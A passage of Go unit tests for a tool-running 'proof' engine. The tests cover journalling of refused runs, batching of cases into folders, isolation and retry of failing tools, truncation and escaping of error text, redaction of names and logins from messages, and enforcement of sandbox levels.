	if !errors.Is(err, port.ErrRefused) || got != nil || !strings.Contains(err.Error(), memoryWhy) {
		t.Fatalf("Run = %+v, %v, want no cell and the refusal, whole", got, err)
	}
	runs := r.runsOf(t)
	if len(runs) != 1 {
		t.Fatalf("the journal holds %d runs, want one: %+v", len(runs), runs)
	}
	run := runs[0]
	v, err := canon.Decode(run.Extra)
	o, isObject := v.(canon.Object)
	if err != nil || !isObject {
		t.Fatalf("the run's extra %s is not one JSON object: %v", run.Extra, err)
	}
	str := func(o canon.Object, k string) string {
		s, _ := o[k].(canon.String)
		return string(s)
	}
	e := model.RunExtra{Command: str(o, "command"), Engine: str(o, "engine"), Word: str(o, "word")}
	if run.ID != "prove-7" || run.Outcome != model.RunDone || len(run.Kept) != 0 || e.Command != "prove" || e.Engine != "0.9.0" || e.Word != "refused" || e.State(run) != "refused" {
		t.Errorf("run %+v extra %+v, want run prove-7 of prove, engine 0.9.0, done, listed refused, no file kept", run, e)
	}
	d, isObject := o["detail"].(canon.Object)
	if !isObject {
		t.Fatalf("the run's extra %s holds no detail object", run.Extra)
	}
	detail := struct{ Outcome, Cause, Tool, Version, Why string }{str(d, "outcome"), str(d, "cause"), str(d, "tool"), str(d, "version"), str(d, "why")}
	if want := (struct{ Outcome, Cause, Tool, Version, Why string }{"refused", "tool refused", "lint", lintVersion, detail.Why}); detail != want || !strings.Contains(detail.Why, memoryWhy) {
		t.Errorf("detail %+v, want the refusal, the tool lint %s and the text %q", detail, lintVersion, memoryWhy)
	}
	r.free(t)
	r.released(t, 1)
}

// TestARefusedRunWithNoIdIsJournalledUnderOneOfItsOwn: a request that names no
// run still leaves the run, under an id the journal accepts.
func TestARefusedRunWithNoIdIsJournalledUnderOneOfItsOwn(t *testing.T) {
	t.Parallel()
	r := newRig(t)
	r.refuse(1, memoryWhy)
	if _, err := r.run(model.Isolated, theCase(3, "src/a.go")); !errors.Is(err, port.ErrRefused) {
		t.Fatalf("Run = %v, want the refusal", err)
	}
	runs := r.runsOf(t)
	if len(runs) != 1 || !strings.HasPrefix(runs[0].ID, "prove-") {
		t.Errorf("runs %+v, want one under a prove- id", runs)
	}
}

// TestARunNothingRefusedLeavesNoRefusalRun: a run that passes, one that
// hits a limit and one whose tool is not here write no refusal.
func TestARunNothingRefusedLeavesNoRefusalRun(t *testing.T) {
	t.Parallel()
	for _, hit := range []bool{false, true} {
		r := newRig(t)
		r.say(1, "")
		r.say(2, "no-x src/a.go\n")
		req := r.request(model.Isolated, theCase(3, "src/a.go"))
		req.Findings = limited(req.Findings, hit)
		if _, err := proof.Run(t.Context(), r.w.Ports(), req); err != nil {
			t.Fatalf("hit %v: Run = %v", hit, err)
		}
		if recs := r.runsOf(t); len(recs) != 0 {
			t.Errorf("hit %v: the journal holds %+v, want none", hit, recs)
		}
	}
	r := newRig(t)
	req := r.request(model.Isolated, theCase(3, "src/a.go"))
	req.Jobs[0].Version = "9.9.9"
	if got, err := proof.Run(t.Context(), r.w.Ports(), req); err != nil || got[0].Reason != model.ReasonToolMissing {
		t.Fatalf("tool missing: Run = %+v, %v", got, err)
	}
	if recs := r.runsOf(t); len(recs) != 0 {
		t.Errorf("tool missing: the journal holds %+v, want none", recs)
	}
}

// TestJudgedIsToldOfEveryCaseAsItIsJudged: the cases judged with no run (no
// pair, reviewed) are told at once, and a batch that runs is told after both
// its sides, so the counts add up to every case and a progress line redraws
// only on work done. A later job that is not here is told too.
func TestJudgedIsToldOfEveryCaseAsItIsJudged(t *testing.T) {
	t.Parallel()
	r := newRig(t)
	r.say(1, "")
	r.say(2, "no-x src/a.go\n")
	req := r.request(model.Isolated, theCase(3, ""), theCase(model.MaxRung, "src/b.go"), theCase(3, "src/a.go"))
	gone := req.Jobs[0]
	gone.Version, gone.Cases = "9.9.9", gone.Cases[2:]
	req.Jobs = append(req.Jobs, gone)
	var told []int
	reads := map[int]int{}
	req.Judged = func(j proof.Job, n int) {
		told = append(told, n)
		reads[len(told)] = len(r.calls)
	}
	if _, err := proof.Run(t.Context(), r.w.Ports(), req); err != nil {
		t.Fatal(err)
	}
	if want := []int{2, 1, 1}; !slices.Equal(told, want) {
		t.Fatalf("judged %v, want %v: the two cases with no run, the batch, the job not here", told, want)
	}
	if reads[1] != 0 || reads[2] != 2 {
		t.Errorf("told after %d and %d reads, want 0 (before any run) and 2 (after both sides)", reads[1], reads[2])
	}
	r.free(t)
}

// A tool may take one folder a run, and a plan holds a bounded number of
// steps, so a batch lies in a bounded number of folders.
// Risk: a book with many pairs cannot be proven at all.
func TestABatchLiesInABoundedNumberOfFolders(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		cases, folders, batches int
	}{
		"as many folders as one batch holds": {16, 16, 1},
		"one folder over":                    {17, 17, 2},
		"a side of a large book":             {40, 40, 3},
		"many files of one folder":           {40, 1, 1},
		"two files a folder":                 {32, 16, 1},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			r := newRig(t)
			var cases []proof.Case
			for i := range c.cases {
				cases = append(cases, theCase(3, fmt.Sprintf("src/d%d/f%d.go", i%c.folders, i)))
			}
			for n := 1; n <= 2*c.batches; n++ {
				r.say(n, "")
			}
			got, err := r.run(model.Isolated, cases...)
			if err != nil || len(got) != c.cases {
				t.Fatalf("Run = %d cells, %v, want %d", len(got), err, c.cases)
			}
			if len(r.calls) != 2*c.batches {
				t.Errorf("%d reads, want %d: two sides of %d batches", len(r.calls), 2*c.batches, c.batches)
			}
		})
	}
}

// Of two files that differ in their extension alone a TypeScript project takes
// one, so a batch holds neither beside the other.
// Risk: the tool faults on the file left out, and every case of the batch runs
// again alone, two rounds each.
func TestABatchHoldsNoTwoPathsThatDifferInTheirExtensionAlone(t *testing.T) {
	t.Parallel()
	r := newRig(t)
	for n := 1; n <= 6; n++ {
		r.say(n, "")
	}
	got, err := r.run(model.Isolated, theCase(3, "src/index.ts"), theCase(3, "src/index.tsx"), theCase(3, "src/index.d.ts"), theCase(3, "src/index.test.ts"))
	if err != nil || len(got) != 4 {
		t.Fatalf("Run = %d cells, %v, want 4", len(got), err)
	}
	if len(r.calls) != 6 {
		t.Errorf("%d reads, want 6: two sides of 3 batches", len(r.calls))
	}
}

// What the plugin says of a tool that did not run is shown far enough to act
// on, as other outside text is, and says where it is cut.
// Risk: a hosted run fails on words nobody can read, or one that drives the
// terminal.
func TestAToolThatDidNotRunIsQuotedFarEnoughToActOn(t *testing.T) {
	t.Parallel()
	said := func(t *testing.T, why string) string {
		t.Helper()
		r := newRig(t)
		s := sideRan(1)
		s.Ran, s.Why = false, why
		r.script(1, s, nil)
		_, err := r.run(model.Isolated, theCase(3, "src/a.go"))
		if !errors.Is(err, proof.ErrOutput) {
			t.Fatalf("Run = %v, want ErrOutput", err)
		}
		return err.Error()
	}
	t.Run("whole, escaped, and without the scratch folder", func(t *testing.T) {
		t.Parallel()
		got := said(t, "typechecking error: named files must be .go files: "+scratch(1)+"/src/a.go\n\x1b[31mred")
		if want := `named files must be .go files: src/a.go\n\x1b[31mred`; !strings.HasSuffix(got, want) {
			t.Errorf("%q does not end %q", got, want)
		}
	})
	t.Run("cut, and it says so", func(t *testing.T) {
		t.Parallel()
		got := said(t, strings.Repeat("x", 397)+" y yz")
		if !strings.Contains(got, "x y... (cut at 400 characters)") || strings.Contains(got, "yz") {
			t.Errorf("%q, want the first 400 characters and that it is cut", got)
		}
	})
}

// Where the caller asks to be told, a tool whose run cannot be counted leaves
// that batch's cells not run, and the rest is proven.
// Risk: one broken tool hides the result of every other.
func TestAToolThatCannotRunDoesNotEndTheOthers(t *testing.T) {
	t.Parallel()
	r := newRig(t)
	broken := sideRan(1)
	broken.Ran, broken.Why = false, "the config was rejected"
	r.script(1, broken, nil)
	r.say(2, "")
	r.say(3, "no-x src/a.go\n")
	r.say(4, "")
	r.say(5, "no-x src/a.go\n")
	// Two cells at one path are two batches.
	req := r.request(model.Isolated, theCase(3, "src/a.go"), theCase(3, "src/a.go"))
	first := req.Jobs[0]
	second := first
	second.Cases = first.Cases[:1]
	req.Jobs = []proof.Job{first, second}
	var told []string
	req.Failed = func(j proof.Job, err error) { told = append(told, j.Tool+": "+err.Error()) }
	got, err := proof.Run(t.Context(), r.w.Ports(), req)
	if err != nil || len(got) != 3 {
		t.Fatalf("Run = %v, %v, want three cells", got, err)
	}
	if !notRun(got[0], model.ReasonToolFailed) || got[1].Result != model.TruthPass || got[2].Result != model.TruthPass {
		t.Errorf("cells = %+v, want the broken batch not run and the rest pass", got)
	}
	if len(told) != 1 || !strings.Contains(told[0], "the config was rejected") {
		t.Errorf("told %q, want the broken tool once, in its own words", told)
	}
	if len(r.calls) != 5 {
		t.Errorf("%d reads, want 5: the broken side only, then both sides of each batch after it", len(r.calls))
	}
	r.free(t)
	r.released(t, 5)
}

// One pair the tool cannot take, a file that is not of its language, fails
// the run of its whole batch: each pair is then run alone.
// Risk: one faulty example hides the result of fifteen others.
func TestOneFaultyPairDoesNotFailItsBatch(t *testing.T) {
	t.Parallel()
	got, told, calls := provenAlone(t, nil, func(paths []string) string {
		if slices.ContainsFunc(paths, func(p string) bool { return strings.Contains(p, "d7/") }) {
			return "src/d7/f.go does not compile"
		}
		return ""
	})
	for i, c := range got {
		if want := i == 7; want != notRun(c, model.ReasonToolFailed) || (!want && c.Result != model.TruthPass) {
			t.Errorf("cell %d = %+v", i, c)
		}
	}
	if len(told) != 1 || !strings.Contains(told[0], "does not compile") || !strings.Contains(told[0], "go.x.1 pair 1") {
		t.Errorf("told %q, want the faulty pair, in the tool's words", told)
	}
	// The batch's good side, then both sides of fifteen and one of the faulty.
	if calls != 32 {
		t.Errorf("%d reads, want 32", calls)
	}
}

// A tool that fails alone three times as it failed the batch is at fault
// itself, and no more is run.
// Risk: a broken install costs a run for every pair.
func TestAToolThatAlwaysFailsIsNotRunForEveryPair(t *testing.T) {
	t.Parallel()
	got, told, calls := provenAlone(t, nil, func([]string) string { return "no such flag" })
	for i, c := range got {
		if !notRun(c, model.ReasonToolFailed) {
			t.Errorf("cell %d = %+v", i, c)
		}
	}
	if len(told) != 1 || !strings.Contains(told[0], "no such flag") {
		t.Errorf("told %q, want the tool's words once", told)
	}
	if calls != 4 {
		t.Errorf("%d reads, want 4: the batch and three pairs", calls)
	}
}

// The func that hides listed names and logins changes which faults are told
// apart for no run: they are compared by the words as they came. What
// is told of a fault holds no listed name.
// Risk: what a message hides decides which cases run, or a listed name is
// printed.
func TestTheNamesListChangesNoRunOfAFault(t *testing.T) {
	t.Parallel()
	long := strings.Repeat("a ", 300)
	names := []string{"zorb", "quux", "blat", "frob"}
	login := func(name string) string { return "https://someone:" + name + "@host.example/r" }
	says := map[string]proof.Say{
		"no func": nil,
		"logins": func(s string) string {
			for _, name := range names {
				s = strings.ReplaceAll(s, login(name), "(not shown)")
			}
			return s
		},
		"a list": func(s string) string {
			return strings.NewReplacer("zorbquuxblat", "<n>", "zorb", "<name>", "quux", "<name>", "blat", "<name>", "frob", "<name>").Replace(s)
		},
		"unreadable": func(string) string { return "(not shown)" },
	}
	for name, say := range says {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			noName := func(told []string) {
				t.Helper()
				if len(told) == 0 {
					t.Error("no fault is told")
				}
				for _, line := range told {
					if name == "a list" && slices.ContainsFunc(names, func(n string) bool { return strings.Contains(line, n) }) {
						t.Errorf("told %q, want no listed name in it", line)
					}
				}
			}
			// Faults that differ in a name alone are each their own.
			read := 0
			_, told, calls := provenAlone(t, say, func([]string) string {
				read++
				return names[(read-1)%len(names)] + " " + long
			})
			noName(told)
			if calls == 4 {
				t.Errorf("%d reads: two faults that differ in a name are one", calls)
			}
			// So are faults that differ in the password of a login alone.
			read = 0
			_, told, calls = provenAlone(t, say, func([]string) string {
				read++
				return login(names[(read-1)%len(names)]) + " " + long
			})
			noName(told)
			if calls == 4 {
				t.Errorf("%d reads: two faults that differ in a login are one", calls)
			}
			// Faults the same up to the cut are one, whatever stands after. The
			// name is longer than what stands for it, so the said cut falls
			// later, on words that differ.
			read = 0
			_, told, calls = provenAlone(t, say, func([]string) string {
				read++
				return "zorbquuxblat " + strings.Repeat("a ", 194) + strings.Repeat("b ", read)
			})
			noName(told)
			if calls != 4 {
				t.Errorf("%d reads, want 4: two faults the same up to the cut are two", calls)
			}
		})
	}
}

// A fault is told apart from another by the first 400 characters of its reason,
// and is said cut between two words.
// Risk: how a message is cut decides which cases run.
func TestAFaultIsToldApartByItsFirstCharacters(t *testing.T) {
	t.Parallel()
	const batchAndThree = 4
	start := strings.Repeat("a ", 197)
	for name, c := range map[string]struct {
		faults [2]string // the reads take them in turn
		one    bool
	}{
		"the word at the limit differs":        {faults: [2]string{start + "northern lights", start + "southern lights"}},
		"a word after the limit differs":       {faults: [2]string{start + "northern lights", start + "northern winds"}, one: true},
		"a byte that is no UTF-8, or its sign": {faults: [2]string{"\xff " + start + "northern", "\uFFFD " + start + "northern"}, one: true},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			read := 0
			_, told, calls := provenAlone(t, nil, func([]string) string {
				read++
				return c.faults[read%2]
			})
			if one := calls == batchAndThree; one != c.one {
				t.Errorf("%d reads, one fault: %v, want %v", calls, one, c.one)
			}
			if len(told) == 0 {
				t.Error("no fault is told")
			}
			for _, line := range told {
				if !strings.HasSuffix(line, "a a... (cut at 400 characters)") {
					t.Errorf("told %q, want it to end between two words", line)
				}
			}
		})
	}
}

// provenAlone proves sixteen pairs of sixteen folders, which are one batch,
// with a tool that does not run where fault says why, under say. It answers the cells, what Failed was told and the reads.
func provenAlone(t *testing.T, say proof.Say, fault func(paths []string) string) (cells []model.Cell, told []string, calls int) {
	t.Helper()
	r := newRig(t)
	var cases []proof.Case
	for i := range 16 {
		cases = append(cases, theCase(3, fmt.Sprintf("src/d%d/f.go", i)))
	}
	req := r.request(model.Isolated, cases...)
	req.Say = say
	seen := map[string]int{}
	req.Findings = func(_ context.Context, _ proof.Job, _ model.Scratch, paths []string) (proof.Side, error) {
		calls++
		s := sideRan(0)
		if why := fault(paths); why != "" {
			s.Ran, s.Why = false, why
			return s, nil
		}
		// The first read of a set of paths is its good side, the next its bad.
		key := strings.Join(paths, " ")
		if seen[key]++; seen[key] == 2 {
			for _, p := range paths {
				s.Findings = append(s.Findings, plugin.Finding{Key: "no-x", Path: &p})
			}
		}
		return s, nil
	}
	req.Failed = func(_ proof.Job, err error) { told = append(told, err.Error()) }
	cells, err := proof.Run(t.Context(), r.w.Ports(), req)
	if err != nil || len(cells) != 16 {
		t.Fatalf("Run = %d cells, %v, want 16", len(cells), err)
	}
	r.free(t)
	return cells, told, calls
}

// TestASandboxedJobIsNeverRunLowerThanItsLevel: under a request at isolated, a
// job held at sandboxed is prepared and keyed there, and its cell says it
// reached it; with no sandbox its cell is not run while the other job's runs,
// and a sandbox that reaches less refuses the run before a read. Risk: a job
// whose examples need the sandbox is run at the request's lower level.
func TestASandboxedJobIsNeverRunLowerThanItsLevel(t *testing.T) {
	t.Parallel()
	request := func(r *rig) proof.Request {
		req := r.request(model.Isolated, theCase(3, "src/a.go"))
		held := req.Jobs[0]
		held.Level, held.Cases = model.Sandboxed, []proof.Case{theCase(3, "src/b.go")}
		req.Jobs = append(req.Jobs, held)
		return req
	}
	t.Run("each job is run at its own level", func(t *testing.T) {
		t.Parallel()
		r := newRig(t)
		r.say(1, "")
		r.say(2, "no-x src/a.go\n")
		r.say(3, "")
		r.say(4, "no-x src/b.go\n")
		req := request(r)
		got, err := proof.Run(t.Context(), r.w.Ports(), req)
		if err != nil || len(got) != 2 {
			t.Fatalf("Run = %+v, %v, want two cells", got, err)
		}
		for i, want := range []model.Level{model.Isolated, model.Sandboxed} {
			if got[i].Result != model.TruthPass || got[i].Reached != model.ProofLevel(want) || got[i].Inputs != proof.Inputs(req.Jobs[i], req.Jobs[i].Cases[0]) {
				t.Errorf("cell %d = %+v, want a pass reached and keyed at %s", i, got[i], want)
			}
		}
		for i, pr := range r.w.Prepared {
			if want := []model.Level{model.Isolated, model.Isolated, model.Sandboxed, model.Sandboxed}[i]; pr.Level != want {
				t.Errorf("folder %d was asked at %s, want %s", i+1, pr.Level, want)
			}
		}
	})
	t.Run("with no sandbox only the other job is run", func(t *testing.T) {
		t.Parallel()
		r := newRig(t)
		r.w.SandboxMissing(model.Sandboxed)
		r.say(1, "")
		r.say(2, "no-x src/a.go\n")
		got, err := proof.Run(t.Context(), r.w.Ports(), request(r))
		if err != nil || len(got) != 2 || len(r.calls) != 2 {
			t.Fatalf("Run = %+v, %v, reads %d, want two cells and the two reads of the first job", got, err, len(r.calls))
		}
		if got[0].Result != model.TruthPass || got[1].Result != model.TruthNotRun || got[1].Reason != model.ReasonSandboxMissing || got[1].Reached != "" {
			t.Errorf("cells = %+v, want a pass, then not run, sandbox missing", got)
		}
	})
	t.Run("a sandbox that reaches less refuses the run", func(t *testing.T) {
		t.Parallel()
		r := newRig(t)
		r.w.SandboxReaches(model.Sandboxed, model.Isolated)
		req := request(r)
		req.Jobs = req.Jobs[1:]
		if got, err := proof.Run(t.Context(), r.w.Ports(), req); !errors.Is(err, proof.ErrLevel) || got != nil || len(r.calls) != 0 {
			t.Errorf("Run = %+v, %v, reads %d, want ErrLevel, no cell and no read", got, err, len(r.calls))
		}
	})
}
